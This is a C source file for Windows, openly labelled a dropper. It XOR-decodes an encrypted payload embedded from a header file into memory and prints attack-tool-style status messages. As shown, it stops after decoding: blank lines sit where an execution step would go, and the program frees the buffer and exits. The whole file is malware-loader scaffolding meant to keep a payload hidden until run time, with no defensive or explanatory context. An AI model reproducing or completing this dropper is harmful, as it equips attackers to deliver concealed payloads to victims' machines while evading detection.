#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <windows.h>
#include "payload.h"

void decode_payload(unsigned char *dest, const unsigned char *src, size_t size, const unsigned char *key, size_t key_len) {
    for (size_t i = 0; i < size; i++) {
        dest[i] = src[i] ^ key[i % key_len];
    }
}

int main(void) {
    printf("[*] Dropper starting...\n");
    printf("[*] Encrypted payload size: %llu bytes\n", (unsigned long long)PAYLOAD_SIZE);
    printf("[*] XOR key length: %zu bytes\n", payload_key_len);

    unsigned char *decoded_payload = (unsigned char *)malloc(PAYLOAD_SIZE);
    if (!decoded_payload) {
        fprintf(stderr, "[-] Failed to allocate memory for payload!\n");
        return 1;
    }

    decode_payload(decoded_payload, payload_data, PAYLOAD_SIZE, payload_key, payload_key_len);
    printf("[+] Payload decoded successfully (first bytes: %c%c)\n", decoded_payload[0], decoded_payload[1]);

    
    

    free(decoded_payload);
    return 0;
}
